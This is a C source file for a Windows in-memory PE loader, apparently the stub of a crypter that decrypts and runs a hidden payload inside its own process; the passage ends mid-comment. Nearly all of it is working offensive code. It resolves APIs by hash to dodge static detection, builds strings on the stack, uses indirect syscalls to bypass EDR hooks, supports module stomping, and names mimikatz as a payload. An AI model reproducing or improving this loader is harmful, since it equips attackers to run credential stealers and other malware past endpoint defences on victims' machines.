/*
 * ==========================================================================
 *  RunPE.c – Local PE Injection (payload executed in OWN process)
 * ==========================================================================
 *
 *  Instead of Process Hollowing (which requires an external host and is
 *  prone to initialization errors), we use Local PE Injection:
 *
 *  1. NtAllocateVirtualMemory — allocate RW in OWN process
 *  2. Copy PE headers and sections
 *  3. FixBaseRelocations      — relocations (if new address != ImageBase)
 *  4. FixImportAddressTable  — manually resolve imports
 *  5. FixMemPermissions       — set per-section memory protection
 *  6. RtlAddFunctionTable     — register x64 SEH exceptions (CRITICAL!)
 *  7. NtFlushInstructionCache — clear instruction cache
 *  8. TLS callbacks, PEB ImageBaseAddress, then EntryPoint/DllMain/export
 *
 *  OPSEC: No VirtualAllocEx / WriteProcessMemory / CreateRemoteThread
 * ==========================================================================
 */

#include "RunPE.h"
#include "NtApi.h"
#include "OpsecFlags.h"
#include "..\Stub\ApiHashing.h"
#include "..\Stub\Common.h"
#include <winternl.h>

/* Lazy-resolved via API hashing — keeping these out of the stub's static IAT
 * removes the "GUI-subsystem exe importing AllocConsole/GetConsoleWindow/
 * ShowWindow + RtlAddFunctionTable" anomaly that flags packers statically. */
typedef BOOLEAN (NTAPI  *pfnRtlAddFunctionTable)(PIMAGE_RUNTIME_FUNCTION_ENTRY, DWORD, DWORD64);
typedef BOOL    (WINAPI *pfnAllocConsole)(void);
typedef HWND    (WINAPI *pfnGetConsoleWindow)(void);
typedef BOOL    (WINAPI *pfnShowWindow)(HWND, int);
typedef BOOL    (WINAPI *pfnSetStdHandle)(DWORD, HANDLE);
typedef HANDLE  (WINAPI *pfnCreateFileW)(LPCWSTR, DWORD, DWORD, LPSECURITY_ATTRIBUTES, DWORD, DWORD, HANDLE);
typedef HMODULE (WINAPI *pfnLoadLibraryW)(LPCWSTR);

#define RELOC_32BIT_FIELD   3
#define RELOC_64BIT_FIELD   10

/* Export hash seed is no longer a fixed compile-time constant.
 * The seed is the first DWORD of the per-build v2 key material in the footer.
 * Builder computes exportHash = Djb2(name, key[0..3]) and stores it.
 * Stub reads key[0..3] before wiping the footer and passes it to RunPE(). */

typedef BOOL  (WINAPI* DLLMAIN_T)(HINSTANCE, DWORD, LPVOID);
typedef VOID  (NTAPI*  TLS_CALLBACK_T)(PVOID, DWORD, PVOID);
typedef VOID  (WINAPI* EXPORT_FUNC_T)(LPCSTR);

typedef struct _BASE_RELOC_ENTRY {
    WORD Offset : 12;
    WORD Type   : 4;
} BASE_RELOC_ENTRY, *PBASE_RELOC_ENTRY;


/* CRT stubs — provided by MSVC intrinsics or the Stub's custom runtime */
extern void* __cdecl memcpy(void*, const void*, size_t);
extern void* __cdecl memset(void*, int, size_t);


/* ============================================================
 *  IAT resolution helpers — no Win32 API surface
 *
 *  These three static functions replace LoadLibraryA + GetProcAddress
 *  so that neither appears in stub.bin's import table or call sites.
 *
 *  RUNPE_LDR_ENTRY lays out the fields of LDR_DATA_TABLE_ENTRY
 *  starting from InMemoryOrderLinks (the field linked by
 *  PEB_LDR_DATA.InMemoryOrderModuleList).  Offsets on x64:
 *    +0x00  InMemoryLinks  (LIST_ENTRY, 16B)
 *    +0x10  _rsv1[2]       (covers InInitializationOrderLinks, 16B)
 *    +0x20  DllBase        (PVOID, 8B)
 *    +0x28  EntryPoint     (PVOID, 8B)
 *    +0x30  _rsv3          (absorbs SizeOfImage + 4B pad, 8B)
 *    +0x38  FullName       (UNICODE_STRING, 16B)
 *    +0x48  BaseName       (UNICODE_STRING, 16B)
 * ============================================================ */
typedef struct _RUNPE_LDR_ENTRY {
    LIST_ENTRY     InMemoryLinks;
    PVOID          _rsv1[2];
    PVOID          DllBase;
    PVOID          EntryPoint;
    PVOID          _rsv3;
    UNICODE_STRING FullName;
    UNICODE_STRING BaseName;
} RUNPE_LDR_ENTRY, *PRUNPE_LDR_ENTRY;

/* Case-insensitive ASCII-vs-wide comparison (module name lookup). */
static BOOL RunPE_NameMatchI(const char* a, const WCHAR* w) {
    while (*a && *w) {
        char   ca = *a; if (ca >= 'A' && ca <= 'Z') ca = (char)(ca + 32);
        WCHAR  cw = *w; if (cw >= L'A' && cw <= L'Z') cw = (WCHAR)(cw + 32);
        if ((WCHAR)ca != cw) return FALSE;
        a++; w++;
    }
    return (*a == '\0' && *w == L'\0');
}

/* Walk PEB InMemoryOrderModuleList — no API call. */
static HMODULE RunPE_GetModule(const char* dllNameA) {
#if defined(_M_X64)
    PPEB pPeb = (PPEB)__readgsqword(0x60);
#else
    PPEB pPeb = (PPEB)__readfsdword(0x30);
#endif
    PPEB_LDR_DATA pLdr  = pPeb->Ldr;
    PLIST_ENTRY   pHead = &pLdr->InMemoryOrderModuleList;
    PLIST_ENTRY   pCur  = pHead->Flink;
    while (pCur != pHead) {
        PRUNPE_LDR_ENTRY e = CONTAINING_RECORD(pCur, RUNPE_LDR_ENTRY, InMemoryLinks);
        if (e->BaseName.Buffer && RunPE_NameMatchI(dllNameA, e->BaseName.Buffer))
            return (HMODULE)e->DllBase;
        pCur = pCur->Flink;
    }
    return NULL;
}

/* Walk module export directory by exact name — replaces GetProcAddress.
 *
 * Forwarded exports: on Win10/11 kernel32 forwards many names to ntdll
 * (e.g. InitializeCriticalSection -> NTDLL.RtlInitializeCriticalSection).
 * For those, the EAT entry does not hold code — it holds an RVA INSIDE the
 * export directory pointing at a "MODULE.Function" string.  Returning that
 * RVA as a function pointer makes the caller execute ASCII text (the Adaptix
 * MinGW agent died exactly this way on its first critsec call).  Forwarders
 * are followed to the target module; depth is bounded for safety. */
static FARPROC RunPE_GetExportR(HMODULE hMod, const char* funcName, int depth);
static FARPROC RunPE_GetExportByOrdinal(HMODULE hMod, DWORD ordinal, int depth);
static HMODULE RunPE_LoadDll(const char* dllNameA);

/* Follows a forwarder: the EAT entry holds an RVA INSIDE the export directory
 * pointing at a "MODULE.Function" / "MODULE.#ord" string instead of code.
 * Shared by the by-name and by-ordinal resolvers; depth-bounded against
 * forwarder cycles. */
static FARPROC RunPE_FollowForwarder(PBYTE pBase, DWORD frva, int depth) {
    if (depth > 4) return NULL;
    const char* fwd = (const char*)(pBase + frva);
    char modName[96];
    int  m = 0;
    /* API-set contract names exceed the old 33-char cap:
     * api-ms-win-core-processthreads-l1-1-1 is 37 chars. */
    while (*fwd && *fwd != '.' && m < 80) modName[m++] = *fwd++;
    if (*fwd != '.') return NULL;
    fwd++;
    modName[m++]='.'; modName[m++]='d'; modName[m++]='l'; modName[m++]='l';
    modName[m] = '\0';
    HMODULE hTarget = RunPE_LoadDll(modName);
    if (!hTarget) return NULL;

    /* API-set contracts resolve to a host module through the loader's API-set
     * schema, not through the host's own EAT: kernel32!GetProcessMitigationPolicy
     * forwards to api-ms-win-core-processthreads-l1-1-1, which LoadLibraryW
     * maps to KERNEL32 again — walking that EAT loops on the same forwarder.
     * GetProcAddress on the API-set handle performs the schema resolution. */
    int isApiSet = custom_is_api_set(modName);
    if (isApiSet) {
        typedef FARPROC (WINAPI *pfnGetProcAddress_t)(HMODULE, LPCSTR);
        HMODULE hRes = GetModuleHandleH(g_Hash_kernel32);
        pfnGetProcAddress_t pGPA = hRes
            ? (pfnGetProcAddress_t)GetProcAddressH(hRes, g_Hash_GetProcAddress)
            : NULL;
        if (!pGPA) {
            hRes = GetModuleHandleH(g_Hash_kernelbase);
            pGPA = hRes ? (pfnGetProcAddress_t)GetProcAddressH(hRes, g_Hash_GetProcAddress) : NULL;
        }
        if (!pGPA) return NULL;

        if (*fwd == '#') {
            DWORD ord = 0;
            fwd++;
            while (*fwd >= '0' && *fwd <= '9') { ord = ord * 10 + (DWORD)(*fwd - '0'); fwd++; }
            return pGPA(hTarget, (LPCSTR)(ULONG_PTR)ord);
        }
        return pGPA(hTarget, fwd);
    }

    if (*fwd == '#') {
        DWORD ord = 0;
        fwd++;
        while (*fwd >= '0' && *fwd <= '9') { ord = ord * 10 + (DWORD)(*fwd - '0'); fwd++; }
        return RunPE_GetExportByOrdinal(hTarget, ord, depth + 1);
    }
    return RunPE_GetExportR(hTarget, fwd, depth + 1);
}

static FARPROC RunPE_GetExportByOrdinal(HMODULE hMod, DWORD ordinal, int depth) {
    PBYTE pBase = (PBYTE)hMod;
    PIMAGE_DOS_HEADER pDos = (PIMAGE_DOS_HEADER)pBase;
    if (pDos->e_magic != IMAGE_DOS_SIGNATURE) return NULL;
    PIMAGE_NT_HEADERS pNt = (PIMAGE_NT_HEADERS)(pBase + pDos->e_lfanew);
    IMAGE_DATA_DIRECTORY exp = pNt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT];
    if (!exp.Size || !exp.VirtualAddress) return NULL;
    PIMAGE_EXPORT_DIRECTORY pExp = (PIMAGE_EXPORT_DIRECTORY)(pBase + exp.VirtualAddress);
    if (ordinal < pExp->Base || ordinal >= pExp->Base + pExp->NumberOfFunctions) return NULL;
    DWORD frva = ((PDWORD)(pBase + pExp->AddressOfFunctions))[ordinal - pExp->Base];
    if (!frva) return NULL;
    if (frva >= exp.VirtualAddress && frva < exp.VirtualAddress + exp.Size)
        return RunPE_FollowForwarder(pBase, frva, depth);
    return (FARPROC)(pBase + frva);
}

static FARPROC RunPE_GetExportR(HMODULE hMod, const char* funcName, int depth) {
    PBYTE pBase = (PBYTE)hMod;
    PIMAGE_DOS_HEADER pDos = (PIMAGE_DOS_HEADER)pBase;
    if (pDos->e_magic != IMAGE_DOS_SIGNATURE) return NULL;
    PIMAGE_NT_HEADERS pNt = (PIMAGE_NT_HEADERS)(pBase + pDos->e_lfanew);
    IMAGE_DATA_DIRECTORY exp = pNt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT];
    if (!exp.Size || !exp.VirtualAddress) return NULL;
    PIMAGE_EXPORT_DIRECTORY pExp = (PIMAGE_EXPORT_DIRECTORY)(pBase + exp.VirtualAddress);
    PDWORD pNames = (PDWORD)(pBase + pExp->AddressOfNames);
    PDWORD pFuncs = (PDWORD)(pBase + pExp->AddressOfFunctions);
    PWORD  pOrds  = (PWORD) (pBase + pExp->AddressOfNameOrdinals);
    for (DWORD i = 0; i < pExp->NumberOfNames; i++) {
        const char* en = (const char*)(pBase + pNames[i]);
        const char* fn = funcName;
        while (*en && *fn && *en == *fn) { en++; fn++; }
        if (*en == *fn) {
            DWORD frva = pFuncs[pOrds[i]];
            if (frva >= exp.VirtualAddress && frva < exp.VirtualAddress + exp.Size)
                return RunPE_FollowForwarder(pBase, frva, depth);
            return (FARPROC)(pBase + frva);
        }
    }
    return NULL;
}

static FARPROC RunPE_GetExport(HMODULE hMod, const char* funcName) {
    return RunPE_GetExportR(hMod, funcName, 0);
}

/* Load a DLL: check PEB first, then call LoadLibraryW found via export walk.
 * Removes LoadLibraryA from stub.bin's IAT — LoadLibraryW is resolved
 * dynamically so only LoadLibraryW's address is touched, not imported. */
typedef HMODULE (WINAPI *RunPE_pfnLoadLibW)(LPCWSTR);
static HMODULE RunPE_LoadDll(const char* dllNameA) {
    HMODULE hK32 = GetModuleHandleH(g_Hash_kernel32);
    if (!hK32) return NULL;
    RunPE_pfnLoadLibW pLLW = (RunPE_pfnLoadLibW)GetProcAddressH(hK32, g_Hash_LoadLibraryW);
    if (!pLLW) return NULL;

    WCHAR w[96]; int i = 0;
    while (dllNameA[i] && i < 95) { w[i] = (WCHAR)(unsigned char)dllNameA[i]; i++; }
    w[i] = L'\0';

    /* The PEB lookup is authoritative in every variant; POLY_SEED only changes
     * the implementation (wide hash vs. name walk). LoadLibraryW is the single
     * fallback, never the first step — otherwise seeds 8-15 would resolve
     * API-set forwarder targets that the other seeds cannot. */
#if (POLY_SEED & 8)
    HMODULE hMod = GetModuleHandleH(Djb2HashW(w));
    if (!hMod) hMod = RunPE_GetModule(dllNameA);
#else
    HMODULE hMod = RunPE_GetModule(dllNameA);
#endif
    if (hMod) return hMod;

    return pLLW(w);
}


static DWORD FixedDjb2A(const char* s, DWORD seed) {
    DWORD h = seed;
    int   c;
    if (!s) return 0;
    while ((c = *s++)) h = ((h << 5) + h) + c;
    return h;
}

/* Walks the export table of an already-mapped PE and returns the function address
 * whose exported name hashes to exportHash using the provided per-build seed. */
static FARPROC FindExportByHash(PBYTE pBase, DWORD exportHash, DWORD seed) {
    PIMAGE_DOS_HEADER pDos = (PIMAGE_DOS_HEADER)pBase;
    PIMAGE_NT_HEADERS pNt  = (PIMAGE_NT_HEADERS)(pBase + pDos->e_lfanew);

    PIMAGE_DATA_DIRECTORY pExpDir =
        &pNt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT];
    if (!pExpDir->Size || !pExpDir->VirtualAddress) return NULL;

    PIMAGE_EXPORT_DIRECTORY pExp =
        (PIMAGE_EXPORT_DIRECTORY)(pBase + pExpDir->VirtualAddress);
    PDWORD pNames     = (PDWORD)(pBase + pExp->AddressOfNames);
    PDWORD pFunctions = (PDWORD)(pBase + pExp->AddressOfFunctions);
    PWORD  pOrdinals  = (PWORD)(pBase  + pExp->AddressOfNameOrdinals);

    for (DWORD i = 0; i < pExp->NumberOfNames; i++) {
        const char* pName = (const char*)(pBase + pNames[i]);
        if (FixedDjb2A(pName, seed) == exportHash) {
            DWORD frva = pFunctions[pOrdinals[i]];
            /* A forwarded export stores an RVA inside the export directory
             * pointing at "MODULE.Function" text, not code. Follow it through
             * the same bounded resolver used by RunPE_GetExportR. */
            if (frva >= pExpDir->VirtualAddress &&
                frva <  pExpDir->VirtualAddress + pExpDir->Size)
                return RunPE_FollowForwarder(pBase, frva, 0);
            return (FARPROC)(pBase + frva);
        }
    }
    return NULL;
}


/* ============================================================
 *  FixImportAddressTable
 *  
 *  Resolves PE imports relative to the allocation base address.
 *  MUST be called before running the EP.
 * ============================================================ */
static BOOL FixImportAddressTable(PBYTE pPeBase, PIMAGE_NT_HEADERS pNtHdrs) {
    PIMAGE_DATA_DIRECTORY pImportDir =
        &pNtHdrs->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_IMPORT];

    if (!pImportDir->Size || !pImportDir->VirtualAddress)
        return TRUE; // No imports – OK

    PIMAGE_IMPORT_DESCRIPTOR pDesc =
        (PIMAGE_IMPORT_DESCRIPTOR)(pPeBase + pImportDir->VirtualAddress);

    while (pDesc->OriginalFirstThunk || pDesc->FirstThunk) {
        LPCSTR  dllName = (LPCSTR)(pPeBase + pDesc->Name);
        HMODULE hDll    = RunPE_LoadDll(dllName);
        if (!hDll) {
            return FALSE;
        }

        /* If OriginalFirstThunk == 0, use FirstThunk as INT */
        PIMAGE_THUNK_DATA pOrig = (PIMAGE_THUNK_DATA)(pPeBase +
            (pDesc->OriginalFirstThunk ? pDesc->OriginalFirstThunk : pDesc->FirstThunk));
        PIMAGE_THUNK_DATA pIAT  = (PIMAGE_THUNK_DATA)(pPeBase + pDesc->FirstThunk);

        while (pOrig->u1.AddressOfData) {
            FARPROC fnAddr = NULL;

            if (IMAGE_SNAP_BY_ORDINAL(pOrig->u1.Ordinal)) {
                /* Import by ordinal — same bounds + forwarder handling as by-name */
                fnAddr = RunPE_GetExportByOrdinal(hDll, IMAGE_ORDINAL(pOrig->u1.Ordinal), 0);
            } else {
                /* Import by name */
                PIMAGE_IMPORT_BY_NAME pByName =
                    (PIMAGE_IMPORT_BY_NAME)(pPeBase + pOrig->u1.AddressOfData);
                fnAddr = RunPE_GetExport(hDll, pByName->Name);
            }

            if (fnAddr) {
                pIAT->u1.Function = (ULONGLONG)fnAddr;
            } else {
                return FALSE;
            }

            pOrig++;
            pIAT++;
        }

        pDesc++;
    }

    return TRUE;
}


/* ============================================================
 *  FixBaseRelocations
 *
 *  Applies base relocations when the PE was loaded at an address
 *  different from OptionalHeader.ImageBase.
 * ============================================================ */
static BOOL FixBaseRelocations(PBYTE pPeBase, PIMAGE_NT_HEADERS pNtHdrs) {
    DWORD_PTR delta = (DWORD_PTR)(pPeBase - pNtHdrs->OptionalHeader.ImageBase);
    if (delta == 0) return TRUE;

    PIMAGE_DATA_DIRECTORY pRelocDir =
        &pNtHdrs->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_BASERELOC];
    if (!pRelocDir->Size || !pRelocDir->VirtualAddress)
        return TRUE;

    DWORD sizeOfImage = pNtHdrs->OptionalHeader.SizeOfImage;
    if (pRelocDir->VirtualAddress >= sizeOfImage)
        return FALSE;

    /* The directory size — not a zero terminator — is the authoritative end
     * (linkers are not required to append a terminator block). Walk whichever
     * comes first. */
    DWORD dirSpan = pRelocDir->Size;
    DWORD imgSpan = sizeOfImage - pRelocDir->VirtualAddress;
    if (dirSpan > imgSpan) dirSpan = imgSpan;

    PBYTE pCur = pPeBase + pRelocDir->VirtualAddress;
    PBYTE pEnd = pCur + dirSpan;

    while (pCur + sizeof(IMAGE_BASE_RELOCATION) <= pEnd) {
        PIMAGE_BASE_RELOCATION pReloc = (PIMAGE_BASE_RELOCATION)pCur;
        if (pReloc->VirtualAddress == 0) break;                 /* terminator / padding */
        if (pReloc->SizeOfBlock < sizeof(IMAGE_BASE_RELOCATION)) return FALSE;
        if (pCur + pReloc->SizeOfBlock > pEnd) return FALSE;

        PBASE_RELOC_ENTRY pEntry =
            (PBASE_RELOC_ENTRY)(pCur + sizeof(IMAGE_BASE_RELOCATION));
        DWORD entryCount =
            (pReloc->SizeOfBlock - sizeof(IMAGE_BASE_RELOCATION)) / sizeof(WORD);

        for (DWORD i = 0; i < entryCount; i++) {
            /* ULONGLONG math — VA+Offset overflows DWORD on malformed input.
             * OOB patch targets are skipped, not fatal: preserves the run for
             * odd payloads while killing the OOB write. */
            ULONGLONG target = (ULONGLONG)pReloc->VirtualAddress + pEntry[i].Offset;
            if (pEntry[i].Type == RELOC_64BIT_FIELD) {
                if (target + sizeof(DWORD_PTR) <= sizeOfImage) {
                    DWORD_PTR* pPatch = (DWORD_PTR*)(pPeBase + target);
                    *pPatch += delta;
                }
            } else if (pEntry[i].Type == RELOC_32BIT_FIELD) {
                if (target + sizeof(DWORD) <= sizeOfImage) {
                    DWORD* pPatch = (DWORD*)(pPeBase + target);
                    *pPatch += (DWORD)delta;
                }
            }
        }

        pCur += pReloc->SizeOfBlock;
    }

    return TRUE;
}


/* ============================================================
 *  FixMemPermissions
 *
 *  Sets memory protections from each section's characteristics.
 *  Normal .text becomes RX; a section marked RWX is preserved as RWX (this
 *  function does not enforce W^X).
 * ============================================================ */
static BOOL FixMemPermissions(PBYTE pPeBase, PIMAGE_NT_HEADERS pNtHdrs) {
    PIMAGE_SECTION_HEADER pSec = IMAGE_FIRST_SECTION(pNtHdrs);

    for (WORD i = 0; i < pNtHdrs->FileHeader.NumberOfSections; i++) {
        SIZE_T sSize = pSec[i].Misc.VirtualSize;
        if (sSize == 0) {
            sSize = pSec[i].SizeOfRawData;
        }

        if (sSize == 0 || !pSec[i].VirtualAddress) {
            continue;
        }

        DWORD  dwChars = pSec[i].Characteristics;
        DWORD  dwProt  = PAGE_NOACCESS;
        DWORD  dwOld   = 0;
        PVOID  pAddr   = (PVOID)(pPeBase + pSec[i].VirtualAddress);

        BOOL bR = (dwChars & IMAGE_SCN_MEM_READ)    != 0;
        BOOL bW = (dwChars & IMAGE_SCN_MEM_WRITE)   != 0;
        BOOL bX = (dwChars & IMAGE_SCN_MEM_EXECUTE) != 0;

        if (bX && bR && bW) dwProt = PAGE_EXECUTE_READWRITE;
        else if (bX && bR)  dwProt = PAGE_EXECUTE_READ;
        else if (bX)        dwProt = PAGE_EXECUTE;
        else if (bR && bW)  dwProt = PAGE_READWRITE;
        else if (bW)        dwProt = PAGE_WRITECOPY;
        else if (bR)        dwProt = PAGE_READONLY;

        /* Reverting back to indirect Syscall to avoid EDR Hooks on VirtualProtect */
        NTSTATUS st = pNtProtectVirtualMemory((HANDLE)-1, &pAddr, &sSize, dwProt, &dwOld);
        if (!NT_SUCCESS(st)) g_OpsecDiag |= OPSEC_DIAG_PE_SECTION_PROT_FAIL;
    }

    return TRUE;   /* soft-fail: a failed section protect must not abort delivery */
}


/* ============================================================
 *  RunPE_ValidatePe
 *
 *  Bounds-checks every header field the loader dereferences BEFORE any of it
 *  is read outside the decompressed buffer. A malformed payload must die here
 *  with a clean exit code — an AV after decryption means a WER dump
 *  containing the plaintext payload.
 *
 *  Codes: 102/103 kept for compatibility; 106 = header geometry,
 *  107 = section geometry. Zero sections is legal (tiny-PE style, EP in
 *  headers). Sections with SizeOfRawData > VirtualSize (FileAlignment
 *  padding) are legal — the copy clamps to SizeOfImage, matching what the
 *  image can hold.
 * ============================================================ */
static DWORD RunPE_ValidatePe(PBYTE pPeFile, DWORD peFileSize) {
    if (peFileSize < sizeof(IMAGE_DOS_HEADER)) return 106;
    PIMAGE_DOS_HEADER pDos = (PIMAGE_DOS_HEADER)pPeFile;
    if (pDos->e_magic != IMAGE_DOS_SIGNATURE) return 102;

    /* Unsigned math: a negative e_lfanew wraps huge and is caught here.
     * peFileSize >= 64 guaranteed above, so the subtraction cannot underflow. */
    ULONG ntOfs = (ULONG)pDos->e_lfanew;
    if (ntOfs > peFileSize - 4 - sizeof(IMAGE_FILE_HEADER)) return 106;

    PIMAGE_NT_HEADERS pNt = (PIMAGE_NT_HEADERS)(pPeFile + ntOfs);
    if (pNt->Signature != IMAGE_NT_SIGNATURE) return 103;

    /* The loader unconditionally reads OptionalHeader through DataDirectory[9]
     * (TLS) — require a full PE32+ optional header inside the buffer. */
    if (pNt->FileHeader.SizeOfOptionalHeader < sizeof(IMAGE_OPTIONAL_HEADER64)) return 106;
    if (pNt->OptionalHeader.Magic != IMAGE_NT_OPTIONAL_HDR64_MAGIC) return 106;
    if ((ULONGLONG)ntOfs + 4 + sizeof(IMAGE_FILE_HEADER) +
        pNt->FileHeader.SizeOfOptionalHeader > peFileSize) return 106;

    DWORD sizeOfImage   = pNt->OptionalHeader.SizeOfImage;
    DWORD sizeOfHeaders = pNt->OptionalHeader.SizeOfHeaders;
    if (!sizeOfImage || !sizeOfHeaders) return 106;
    if (sizeOfHeaders > sizeOfImage || sizeOfHeaders > peFileSize) return 106;

    WORD numSections = pNt->FileHeader.NumberOfSections;
    if (numSections > 0) {
        ULONGLONG secEnd = (ULONGLONG)ntOfs + 4 + sizeof(IMAGE_FILE_HEADER) +
            pNt->FileHeader.SizeOfOptionalHeader +
            (ULONGLONG)numSections * sizeof(IMAGE_SECTION_HEADER);
        if (secEnd > peFileSize) return 106;

        PIMAGE_SECTION_HEADER pSec = IMAGE_FIRST_SECTION(pNt);
        for (WORD i = 0; i < numSections; i++) {
            if (pSec[i].SizeOfRawData == 0) continue;
            /* VA == 0 would overwrite the copied headers; raw data past the
             * file means a truncated payload. Both are fatal. */
            if (pSec[i].VirtualAddress == 0 || pSec[i].VirtualAddress >= sizeOfImage)
                return 107;
            if (pSec[i].PointerToRawData > peFileSize ||
                pSec[i].SizeOfRawData > peFileSize - pSec[i].PointerToRawData)
                return 107;
        }
    }

    return 0;
}


/* ============================================================
 *  RunPE_SetupConsole — console for CUI payloads (idempotent)
 *
 *  Ideally runs before anything loads a DLL into this process; the Stub does so
 *  only in the --show-console path, while the default path reaches this call
 *  after Loader_DecryptExec.  The pool DLLs used
 *  for module stomping (mshtml/msi/dbghelp/…) depend on the legacy msvcrt.dll,
 *  whose _ioinit runs in DllMain on PROCESS_ATTACH and binds fd 0/1/2 to whatever
 *  GetStdHandle returns at that instant.  If no console exists yet, those fds are
 *  bound to invalid handles for the whole process lifetime: the payload's
 *  wprintf() writes nothing and fgetws() returns EOF immediately, spinning at
 *  100% CPU.  Payloads built against ucrt (static CRT) initialise stdio at their
 *  own entry point and never show the bug — mimikatz 2.2.0 links msvcrt and does.
 *
 *  Called from Stub.cpp before Loader_DecryptExec when OPSEC_FLAG_SHOW_CONSOLE is
 *  set, and from RunPE for the default hidden-console case. If a console is
 *  already attached it is not allocated again; SHOW_CONSOLE rebinds and shows
 *  it, while the default path hides it.
 * ============================================================ */
void RunPE_SetupConsole(DWORD opsecFlags) {
    HMODULE hK32 = GetModuleHandleH(g_Hash_kernel32);
    pfnAllocConsole     pAllocConsole     = (pfnAllocConsole)    GetProcAddressH(hK32, g_Hash_AllocConsole);
    pfnGetConsoleWindow pGetConsoleWindow = (pfnGetConsoleWindow)GetProcAddressH(hK32, g_Hash_GetConsoleWindow);
    if (!pAllocConsole || !pGetConsoleWindow) return;

    if (!pGetConsoleWindow()) {
        pAllocConsole();
        if (!pGetConsoleWindow()) return;   /* allocation failed — nothing to show */
    }

    /* --show-console: AllocConsole only fills in std handles that are NULL.
     * A process started from cmd/PowerShell inherits the parent's handles, so the
     * payload would keep writing to the parent console and read its input buffer.
     * Rebind all three to the new console's device handles. */
    if (opsecFlags & OPSEC_FLAG_SHOW_CONSOLE) {
        pfnCreateFileW  pCreateFile  = (pfnCreateFileW) GetProcAddressH(hK32, g_Hash_CreateFileW);
        pfnSetStdHandle pSetStdHandle = (pfnSetStdHandle)GetProcAddressH(hK32, g_Hash_SetStdHandle);
        if (pCreateFile && pSetStdHandle) {
            /* Stack-built device names — no plaintext "CONOUT$" in .rdata */
            WCHAR wConIn[7]  = { L'C', L'O', L'N', L'I', L'N', L'$', L'\0' };
            WCHAR wConOut[8] = { L'C', L'O', L'N', L'O', L'U', L'T', L'$', L'\0' };
            HANDLE hIn  = pCreateFile(wConIn,  GENERIC_READ | GENERIC_WRITE,
                                      FILE_SHARE_READ | FILE_SHARE_WRITE, NULL, OPEN_EXISTING, 0, NULL);
            HANDLE hOut = pCreateFile(wConOut, GENERIC_READ | GENERIC_WRITE,
                                      FILE_SHARE_READ | FILE_SHARE_WRITE, NULL, OPEN_EXISTING, 0, NULL);
            if (hIn != INVALID_HANDLE_VALUE)
                pSetStdHandle(STD_INPUT_HANDLE, hIn);
            if (hOut != INVALID_HANDLE_VALUE) {
                pSetStdHandle(STD_OUTPUT_HANDLE, hOut);
                pSetStdHandle(STD_ERROR_HANDLE,  hOut);
            }
        }
    }

    HWND hConsole = pGetConsoleWindow();
    if (hConsole) {
        /* The stub is GUI-subsystem, so user32 may not be mapped yet —
         * load it on demand (normal behaviour for GUI apps). */
        HMODULE hUser32 = GetModuleHandleH(g_Hash_user32);
        if (!hUser32) {
            pfnLoadLibraryW pLLW = (pfnLoadLibraryW)GetProcAddressH(hK32, g_Hash_LoadLibraryW);
            if (pLLW) {
                /* Stack-built to keep "user32.dll" out of .rdata */
                WCHAR wUser32[11];
                wUser32[0]=L'u'; wUser32[1]=L's'; wUser32[2]=L'e'; wUser32[3]=L'r';
                wUser32[4]=L'3'; wUser32[5]=L'2'; wUser32[6]=L'.'; wUser32[7]=L'd';
                wUser32[8]=L'l'; wUser32[9]=L'l'; wUser32[10]=L'\0';
                hUser32 = pLLW(wUser32);
            }
        }
        if (hUser32) {
            pfnShowWindow pShowWindow = (pfnShowWindow)GetProcAddressH(hUser32, g_Hash_ShowWindow);
            if (pShowWindow)
                pShowWindow(hConsole, (opsecFlags & OPSEC_FLAG_SHOW_CONSOLE) ? SW_SHOW : SW_HIDE);
        }
    }
}


/* ============================================================
 *  RunPE – main function: Local PE Injection
 * ============================================================ */
DWORD RunPE(BYTE* pPeFile, DWORD peFileSize, DWORD exportHash, DWORD exportSeed, LPCSTR pExportArg, void (*PreExecuteCb)(void), DWORD opsecFlags, PVOID pPreMappedBase) {
    if (!pPeFile) return 101;

    /* 1. Validate geometry, then parse headers */
    DWORD geoErr = RunPE_ValidatePe(pPeFile, peFileSize);
    if (geoErr) return geoErr;

    PIMAGE_DOS_HEADER pDos = (PIMAGE_DOS_HEADER)pPeFile;
    PIMAGE_NT_HEADERS pNt = (PIMAGE_NT_HEADERS)(pPeFile + pDos->e_lfanew);

    DWORD  sizeOfImage = pNt->OptionalHeader.SizeOfImage;

    /* 1.5. Console for CUI payloads.  RunPE_SetupConsole is idempotent, so the
     * early call from Stub.cpp (before module stomping) wins when --show-console
     * is set; otherwise this is where the default hidden console is created. */
    if (pNt->OptionalHeader.Subsystem == IMAGE_SUBSYSTEM_WINDOWS_CUI)
        RunPE_SetupConsole(opsecFlags);

    /* 2. Use the pre-mapped MEM_IMAGE view when supplied; otherwise allocate
     *    RW in our own process. */
    PBYTE pBase = NULL;
    if (pPreMappedBase) {
        pBase = (PBYTE)pPreMappedBase;
    } else {
        PVOID  pBaseVoid = NULL;
        SIZE_T allocSize = (SIZE_T)sizeOfImage;
        NTSTATUS status = pNtAllocateVirtualMemory(
            (HANDLE)-1,   /* NtCurrentProcess() */
            &pBaseVoid,
            0,
            &allocSize,
            MEM_RESERVE | MEM_COMMIT,
            PAGE_READWRITE
        );
        if (!NT_SUCCESS(status)) return (DWORD)status;
        pBase = (PBYTE)pBaseVoid;
    }

    DWORD sizeOfHeaders = pNt->OptionalHeader.SizeOfHeaders;
    if (pPreMappedBase) {
        /* The host view carries host data where a private allocation would be
         * zero: the headers and the .bss tail of every section. Zero exactly
         * those ranges (not the whole image) to avoid COW-ing every page. */
        memset(pBase, 0, sizeOfHeaders);
        PIMAGE_SECTION_HEADER pZero = IMAGE_FIRST_SECTION(pNt);
        for (WORD zi = 0; zi < pNt->FileHeader.NumberOfSections; zi++) {
            DWORD raw  = pZero[zi].SizeOfRawData;
            DWORD vsize = pZero[zi].Misc.VirtualSize;
            if (vsize <= raw || pZero[zi].VirtualAddress >= sizeOfImage) continue;
            DWORD avail = sizeOfImage - pZero[zi].VirtualAddress;
            if (raw >= avail) continue;
            DWORD off  = pZero[zi].VirtualAddress + raw;
            DWORD tail = vsize - raw;
            if (tail > sizeOfImage - off) tail = sizeOfImage - off;
            if (tail) memset(pBase + off, 0, tail);
        }
    }

    /* 3. Copy PE headers */
    memcpy(pBase, pPeFile, sizeOfHeaders);

    /* 4. Copy PE sections — clamped to SizeOfImage; the validator guarantees
